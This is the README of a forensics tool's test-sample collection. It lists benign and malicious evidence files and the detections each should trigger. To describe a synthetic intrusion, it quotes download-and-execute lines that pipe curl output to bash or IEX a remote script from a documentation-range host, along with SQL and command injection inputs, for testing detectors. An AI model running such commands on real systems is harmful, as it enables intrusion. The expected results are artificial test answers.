# TetraTrace test samples

Two evidence sets for trying every TetraTrace worker and workflow template:

- **`benign/`**: ordinary office evidence. The workers find plenty (names, dates,
  domains, links, metadata, logins), but nothing suspicious. Use it to show what a
  clean result looks like.
- **`malicious/`**: one intrusion story told across every evidence type, with many
  indicators of compromise (IOCs). Phishing email → macro/PDF lure → C2 beacon on
  `invoice-pay.top` / `203.0.113.50` → SSH brute force from `203.0.113.66` on `web01`
  → `sudo curl | bash`, backdoor user `support`, exfiltration over FTP.

**Nothing here is real malware.** Every file is inert text, a harmless document, a
recorded log or a fabricated packet capture. `eicar.com` and the `invoice.pdf.exe`
attachment contain the EICAR string, the industry-standard antivirus *test* string:
it is harmless, but antivirus software (including on a presentation laptop) will flag
or quarantine it and the `malicious/email/invoice-phish.eml` that carries it.
`benign-test.exe` only prints a message (source: `src/benign_pe.c`). `dropper.ps1`
is commented out line by line. All addresses are private or documentation ranges
(RFC 1918, RFC 5737: `192.0.2.0/24`, `198.51.100.0/24`, `203.0.113.0/24`), and the
domains are reserved (`.example`, `.invalid`) or made up (`invoice-pay.top`,
`micros0ft-support.top`).

Regenerate everything with `./generate.sh` (dependencies and the NixOS command are at
the top of the script). The output is deterministic.

## How to run a sample

Upload the file(s), create a workflow from a template and run it. Templates:

| Template | Use for |
|----------|---------|
| TetraTrace: Disk image triage | `*/disk/*.img` |
| TetraTrace: Disk deep dive (extras) | `*/disk/*.img` (needs the upstream workers) |
| TetraTrace: Memory triage | `benign/memory/win-xp-laptop-2005-06-25.img` (download it first, see below) |
| TetraTrace: Network triage | `*/network/*.pcap` |
| TetraTrace: Phishing email | `*/email/*.eml` |
| TetraTrace: Suspicious document | `*/documents/*`, `*/email` attachments, `*/files/*` |
| TetraTrace: Log review | `*/logs/*` |

The IOC extractor runs in every template. YARA (malware worker) and ClamAV run in the
disk, email and document templates; for `files/` use "Suspicious document" (it runs
documents, YARA, ClamAV and IOCs) or add the tasks by hand.

## benign/ (expected: nothing suspicious)

| File | What it is | Expected result |
|------|-----------|-----------------|
| `network/office-day.pcap` | 1,106 packets, 2026-11-23 08:52–09:06 UTC, LAN `192.168.10.0/24`: NTP, 66 DNS lookups (A, AAAA, CNAME) for `example.com`, `docs.example.org`, `calendar.example.org`, `mail.example.net`, …; 40 TLS 1.3 sessions with SNI; APT update check over HTTP (`updates.example.com`, 304/200); printer status page; SMB2 to the file server (file names `Finance\Q3-2026\quarterly-report.pdf`, `HR\handbook-2026.docx`, …); SSH to `git.example.com` | Network: risk **LOW**, 1 finding (LOW, unencrypted HTTP, 6 packets). Suricata: TLS SNI, DNS and HTTP metadata (alerts, if any, should be informational). IOC: ~25 domains |
| `email/team-lunch.eml` | Internal invite, 3 Received hops, SPF/DKIM/DMARC pass, DKIM-Signature, Thunderbird; 3 links; attachments `team-lunch.ics`, `thai-garden-menu.png` | Email: **INFO**, "NO RED FLAGS FOUND". IOC: URLs, domains, emails, relay IPs |
| `email/quarterly-report.eml` | Finance mail via Exchange, auth pass; links to the finance wiki; attachments `quarterly-report.pdf`, `q3-figures.csv` | Email: **INFO**. Chained document analysis of the PDF: INFO |
| `documents/quarterly-report.pdf` | 4-page PDF 1.7, Title "Quarterly Report Q3 2026", Author Raj Patel, LibreOffice creator/producer, created/modified 2026-10-09; URLs only as text, no actions | Documents: **INFO** "NO ACTIVE CONTENT FOUND" (13 objects, 4 pages, 0 incremental updates). YARA: no match |
| `documents/meeting-notes.docx` | OOXML, no macros; core.xml creator Alice Nguyen, last modified by Bob Martins, revision 7, created 2026-11-02 09:28, modified 11:04 | Documents: **INFO**. IOC: hosts and URLs from the notes |
| `logs/auth.log` | `fileserver01`, 316 lines over 21–23 Nov: hourly cron, key logins for alice/bob/carol/deploy/backup from the LAN, a few password typos, `sudo apt update` / `systemctl` | Logs: **INFO** (only "Commands run with sudo") |
| `logs/access.log` | 1,704 requests over 14 h from 11 clients: pages + assets, 200/304, some 404, contact form 302, Googlebot, health checks | Logs: **INFO** (2xx/3xx/4xx counts, busiest client) |
| `logs/System.evtx` | Real Windows System log (1,601 records, 2012) | Logs: **MEDIUM** — 4 × "Remote administration service installed (PsExec-style)" plus LOW driver installs. This is an admin's PsExec use, a good example of a lead that needs context rather than a compromise |
| `files/q3-figures.csv`, `staff-directory.csv`, `release-notes.txt`, `clean-document.txt`, `backup.sh` | Ordinary data and a tar/rsync backup script | YARA: no matches (INFO). IOC: emails, domains, URLs |

## malicious/ (expected: many findings)

| File | What it is | Expected result |
|------|-----------|-----------------|
| `network/c2-beacon.pcap` | 503 packets, 2026-11-24 02:11–02:20 UTC. SYN scan of `web01` (`10.20.30.10`) on 30 ports from `203.0.113.66`; sqlmap `UNION SELECT` and `../../etc/passwd` over HTTP; Telnet login `admin/admin` to the router; 16 DGA NXDOMAINs `*.example-c2.invalid` + a TXT DNS-tunnel lookup; `invoice-pay.top` → `203.0.113.50`; `GET /gate.php`, 6 POST beacons (`id=WS07-4F2A9C&host=FIN-WS07&user=jdoe…`), `GET /x.sh` whose body is `curl … \| bash`; TLS SNI `cdn.invoice-pay.top`; FTP `USER drop_ws07` / `PASS Xf1l-2026!` and `STOR finance-q3-export.zip`; SSH burst from `198.51.100.23` | Network: risk **HIGH**, 5 findings: port scan (30 ports), NXDOMAIN burst (17), FTP (40 packets), Telnet (28), HTTP. Suricata (ET Open): scan, sqlmap/`.top` DNS and cleartext alerts depending on the rule set. IOC: `invoice-pay.top`, `ftp://203.0.113.80/`, `http://invoice-pay.top/x.sh`, DGA names |
| `network/suspicious-traffic.pcap` | The original single-story capture (`src/make_pcap.py`), 148 packets | Network: **HIGH**, 5 findings (scan of 25 ports by `10.10.0.66`, 12 NXDOMAINs, FTP, Telnet, HTTP) |
| `email/invoice-phish.eml` | From `"billing@microsoft.com" <billing@micros0ft-support.top>`, Reply-To a freemail, SPF fail / DKIM none / DMARC fail, relay `[203.0.113.50]`, PHPMailer; link text `https://portal.microsoft.com` → `http://invoice-pay.top/gate.php`, bare-IP link, tracking pixel; attachments `invoice.pdf.exe` (EICAR) and `payment-details.docx` (DDE) | Email: **CRITICAL** "LIKELY PHISHING", 9 findings (DMARC fail, display-name spoof, 2 × link mismatch, double extension, SPF fail, Reply-To, bare IP, urgency). Chained: ClamAV flags `invoice.pdf.exe` (EICAR), YARA `EICAR_Test_File`, documents HIGH on the DDE docx |
| `email/password-reset.eml` | "IT Service Desk", SPF softfail / DKIM fail / DMARC fail, punycode link `xn--exmple-sso-r5a.com`, bare-IP link, `reset-form.html` attachment (inert form posting to `203.0.113.50`) | Email: **CRITICAL**, 7 findings (DMARC, punycode, HTML attachment, bare IP, …) |
| `documents/invoice-js.pdf` | Invoice lure: `/OpenAction` + `/J#61vaScript` (obfuscated name) running inert JS, page `/AA`, `/Launch` (`cmd.exe /c echo …`), `/EmbeddedFile` `invoice-details.txt`, `/URI` to `invoice-pay.top`, `/AcroForm` + `/SubmitForm`; metadata rewritten in an incremental update (Producer "PyPDF2", ModDate 2026-11-24 01:30) | Documents: **CRITICAL**, 11 findings (JavaScript, auto-run JS, Launch, obfuscated names, OpenAction, AA, SubmitForm, EmbeddedFile, URI, AcroForm); 1 incremental update; link `invoice-pay.top/gate.php` |
| `documents/remittance-template.docx` | Synthetic remote-template injection: `attachedTemplate` → `http://invoice-pay.top/templates/remittance.dotm`, plus an external hyperlink; author "Administrator", 2 minutes editing | Documents: **HIGH** (external template HIGH, link LOW) |
| `documents/dde-test.docx` | oletools test file with a DDE field | Documents: **HIGH** (DDE) |
| `documents/excel4_sample_macro.xlsm` | oletools test file with an Excel 4.0 macro sheet | Documents: **HIGH** (XLM macro sheet) |
| `documents/oleform-PR314.docm` | oletools test file: VBA (4 modules) with ActiveX event handlers | Documents: **MEDIUM** (macros, click/change handlers, hex strings), macro code in the report |
| `documents/sample_with_vba.ppt` | oletools test file: PowerPoint 97 with VBA | Documents: **MEDIUM** (macro, `Action_Click`) |
| `logs/auth.log` | `web01`, 290 lines, 22–24 Nov: normal days, then 42 failures from `203.0.113.66` (root, admin, deploy, …), 15 from `198.51.100.23`, `Accepted password for deploy`, `sudo … curl -fsSL http://203.0.113.50/x.sh \| bash`, `useradd support`, `usermod add 'support' to group 'sudo'`, `su` to root, reverse shell in `/etc/cron.d/sync`, later logins as `support` and `root` | Logs: **HIGH**: login after brute force (×3), suspicious sudo command, user added to sudo; MEDIUM: brute force (×2), new user, su to root; LOW: password changed |
| `logs/access.log` | 1,454 requests; at 02:14 `203.0.113.66` runs Nikto and sqlmap: `.git/config`, `.env`, `../../etc/passwd`, `<script>`, `UNION SELECT`, `SLEEP(5)`, `;id`, `$(whoami)`, web shell `uploads/sync.php` | Logs: **HIGH**: SQL injection (6), command injection (3); MEDIUM: path traversal, XSS, scanner UAs nikto + sqlmap; LOW: sensitive files |
| `logs/DE_1102_security_log_cleared.evtx` | EVTX-ATTACK-SAMPLES | Logs: **HIGH** Security log cleared (1102) |
| `logs/LM_Remote_Service02_7045.evtx` | EVTX-ATTACK-SAMPLES | Logs: **HIGH** service running `cmd.exe` (7045) |
| `logs/Network_Service_Guest_added_to_admins_4732.evtx` | EVTX-ATTACK-SAMPLES | Logs: **HIGH** member added to Administrators (4732) |
| `logs/DE_Fake_ComputerAccount_4720.evtx` | EVTX-ATTACK-SAMPLES | Logs: **MEDIUM** account created (4720) |
| `files/eicar.com` | EICAR test string | YARA `EICAR_Test_File` (info), ClamAV `Eicar-Test-Signature` |
| `files/mimikatz-strings.txt` | Mimikatz banner and module commands (text) | YARA **HIGH** `Credential_Dumping_Tool_Strings` |
| `files/ransom-note.txt` | "Your files have been encrypted", BTC addresses, `vssadmin delete shadows`, `.onion` | YARA **HIGH** `Ransomware_Note_Strings`; IOC: 2 BTC addresses |
| `files/dropper.ps1` | Commented-out `IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.50/a.ps1')`, certutil, bitsadmin, Run key | YARA **MEDIUM** `Suspicious_Download_And_Execute`; IOC: URLs, Windows paths |
| `files/suspicious-script.txt` | Logged download-and-execute commands | YARA **MEDIUM** `Suspicious_Download_And_Execute` |
| `files/benign-test.exe` | Harmless PE (`src/benign_pe.c`) whose strings name injection APIs; compile time set to 2026-11-20 | YARA **MEDIUM** `Windows_PE_Executable`, `Suspicious_Process_Injection_APIs`, PE sections/imports |
| `files/iocs.txt` | Threat-report style list, defanged and plain | IOC: 8 URLs, 10 domains (incl. punycode), 4 IPs, 4 emails, SHA-256/SHA-1/MD5 hashes, 3 BTC addresses, 3 registry keys, 3 Windows paths |
| `files/attacker-bash_history.txt` | The attacker's shell history on web01 | IOC: URLs, IPs, FTP credentials in a URL |
| `files/yara-test-sample.txt` | Contains `TETRATRACE_TEST_STRING` | Custom rule below → `TetraTrace_Test` (HIGH, custom rules count as HIGH) |

Custom YARA rule for the demo (paste into the YARA task settings):

```
rule TetraTrace_Test
{
    strings:
        $a = "TETRATRACE_TEST_STRING"
    condition:
        $a
}
```

Known quirk: the IOC extractor reports `hh:mm:ss` times in logs and email headers as
IPv6 addresses and some dotted names (`alice.nguyen`, `header.from`) as domains.

## Disk images

Built by `src/make_disks.sh` (Sleuth Kit worker, template "Disk image triage" or
"Disk deep dive (extras)"):

- `benign/disk/workstation.img`: an ordinary laptop. MBR with an ext4 `HOME`
  partition and a FAT16 `USBDATA` partition; normal documents, photos and logs; a
  few harmless deleted files whose content remains in unallocated space; a
  fragmented file; cleanly unmounted (healthy).
- `malicious/disk/web01-compromised.img`: the compromised web server. MBR with a
  FAT16 `BOOT` and an ext4 `ROOTFS` partition; brute-force logs, `sudo curl | bash`,
  a UID 0 backdoor user, cron persistence, a web shell, the EICAR file; deleted
  credentials, exfil list and dropper script recoverable from unallocated space; a
  fragmented SQL dump; superblock marked "not cleanly unmounted".

Expected `auto` (default command) results:

| Image | Partition | Expected in the report |
|-------|-----------|------------------------|
| `benign/disk/workstation.img` | p1 ext4 HOME (sector 2048) | 50 files, 34 deleted entries (`draft-v1.txt`, `shopping-list.txt`, 32 expired thumbnails), `holiday-clip.bin` in 34 fragments, 3 harmless remnants in unallocated space (an album link, `sam.taylor@example.com`), "Cleanly unmounted", journaling on |
| | p2 FAT16 USBDATA (sector 34816) | 3 deleted entries (`_OPY0001.TMP`, `_MG_0003.JPG`, `_OTES.TXT`), `PANO_0004.JPG` in 2 fragments, 1 remnant (a sync link) |
| `malicious/disk/web01-compromised.img` | p1 FAT16 BOOT (sector 2048, bootable) | deleted `grub/grub.cfg.bak`, remnant `... rw init=/bin/bash` |
| | p2 ext4 ROOTFS (sector 18432) | 57 files, 39 deleted entries led by `root/creds.txt`, `tmp/.x/x.sh`, `tmp/.x/exfil-list.txt` (block pointers kept: recoverable), `var/www/html/backup.sql` in 36 fragments, 8 remnants (`db_pass=Winter2026! api_key=AKIAEXAMPLEKEY1234`, `curl -s http://203.0.113.50/stage2 ...`, an exfil upload URL, test card numbers), "NOT cleanly unmounted" |

Other commands: `mmls` shows both partitions; `fls` with `-o 18432 -r -p` lists the server
filesystem including the deleted files (`*`); `istat` with `-o 18432 <inode>` shows a
deleted file's times. The deleted ext4 entries whose inode numbers were reused by later
files are expected (that is how ext4 behaves). On the malicious image ClamAV flags
`tmp/.x/eicar.com` and YARA flags the credential-dumper strings in `tmp/.x/notes.txt` when
the deep dive extracts them.

## Memory (Volatility 3)

A memory image cannot be synthetic (Volatility needs real kernel structures) and is too
large for git, so it is **not in the repository**. Download it with:

    scripts/get-memory-sample.sh

This saves `benign/memory/win-xp-laptop-2005-06-25.img` (172 MB download, 512 MB
unpacked; git-ignored) and checks both SHA-256 sums:

| File | SHA-256 |
|------|---------|
| `win-xp-laptop-2005-06-25.img.gz` (download) | `4cbdd5725adbb9505c8b3f4a51f0f042bac8dd53bf1dcc4b3bb7c71a6c8a74cd` |
| `win-xp-laptop-2005-06-25.img` | `c4aeeb1b461378eef796944884d1d60adaa99cbae4d035923c144b08deee1e6e` |

It is a clean Windows XP SP2 laptop captured on 25 June 2005 by NIST for the CFReDS
project, now part of the Volatility 3 test corpus
([volatility3-test-data](https://github.com/volatilityfoundation/volatility3-test-data),
release v0.0.1). No malware: an ordinary office laptop with Firefox, Internet Explorer, Symantec
antivirus and a Sygate firewall; `cmd.exe` → `dd.exe` is the memory capture itself. `scripts/showcase.py` runs it as part of the benign set
(or alone: `--sets benign --only memory`) and skips it when the file is missing. Windows
symbols are downloaded from Microsoft on the first run and kept in the `vol3-symbols`
volume.

Template "Memory triage" (Volatility: 17 s, or about a minute on the first run while symbols download; the IOC scan of 512 MB: about 5½ minutes):

| Task | Expected result |
|------|-----------------|
| Windows triage | **LOW**, "no injected code found". XP SP2 build 2600.xpsp_sp2_gdr.050301-1519, 32-bit, 1 CPU, captured 2005-06-25 16:58:47 UTC; 47 processes (`firefox.exe`, `iexplore.exe`, `Rtvscan.exe`, `Smc.exe`, `dd.exe`, …); malfind finds no MZ headers in private RWX memory, only 20 RWX regions in 9 processes (browser JIT, antivirus and firewall hooks: ordinary), which make the priority LOW. NetScan is skipped (Vista and later only) |
| YARA scan of memory | **HIGH, a false positive**: `Suspicious_Process_Injection_APIs` and `Suspicious_Download_And_Execute` match API names (`WriteProcessMemory`, `URLDownloadToFile`, …) that every Windows memory image contains. It shows why a raw-memory YARA hit is a lead to check against the process list, not a verdict |
| IOCs in memory | ~26,700 indicators (browser history, certificate URLs, Windows paths): a lot of noise, as expected from raw memory |
| Image metadata | "unknown type" (a raw memory image has no file metadata) |

Individual plugins (put the name in the plugin field):

| Plugin | Arguments | Expected result |
|--------|-----------|-----------------|
| `windows.info.Info` | | XP SP2 (build 2600), 32-bit, system time 2005-06-25 16:58:47 |
| `windows.pslist.PsList` | | 47 processes |
| `windows.pstree.PsTree` | | `firefox.exe`, `iexplore.exe` and `cmd.exe` → `dd.exe` under `explorer.exe` |
| `windows.cmdline.CmdLine` | | Command line of every process |
| `windows.malfind.Malfind` | `--pid 2160` | 3 RWX regions in `firefox.exe`, no MZ header |

`windows.netscan.NetScan` only supports Vista and later, so it fails on this image.

## Sources and licenses

Everything not listed here was written for TetraTrace (`src/`) and is covered by the
repository license.

| Files | Source | License |
|-------|--------|---------|
| `malicious/documents/dde-test.docx`, `oleform-PR314.docm`, `sample_with_vba.ppt`, `excel4_sample_macro.xlsm` (also `payment-details.docx` inside `invoice-phish.eml`) | [oletools](https://github.com/decalage2/oletools) test data by Philippe Lagadec | BSD-2-Clause, see `malicious/documents/OLETOOLS-LICENSE.md` |
| `malicious/logs/*.evtx` | [EVTX-ATTACK-SAMPLES](https://github.com/sbousseaden/EVTX-ATTACK-SAMPLES) by Samir Bousseaden | GPL-3.0, see `malicious/logs/EVTX-ATTACK-SAMPLES-LICENSE.txt` |
| `benign/logs/System.evtx` | `tests/data/system.evtx` from [python-evtx](https://github.com/williballenthin/python-evtx) by Willi Ballenthin | Apache-2.0 |
| `benign/memory/win-xp-laptop-2005-06-25.img` (not in git, downloaded by `scripts/get-memory-sample.sh`) | NIST CFReDS, via the Volatility Foundation's [volatility3-test-data](https://github.com/volatilityfoundation/volatility3-test-data) | [Volatility Software License 1.0](https://www.volatilityfoundation.org/license/vsl-v1.0); not redistributed here |

`src/make_samples.py` copies these from `--third-party DIR`, keeps existing copies, or
downloads them from the upstream repositories.
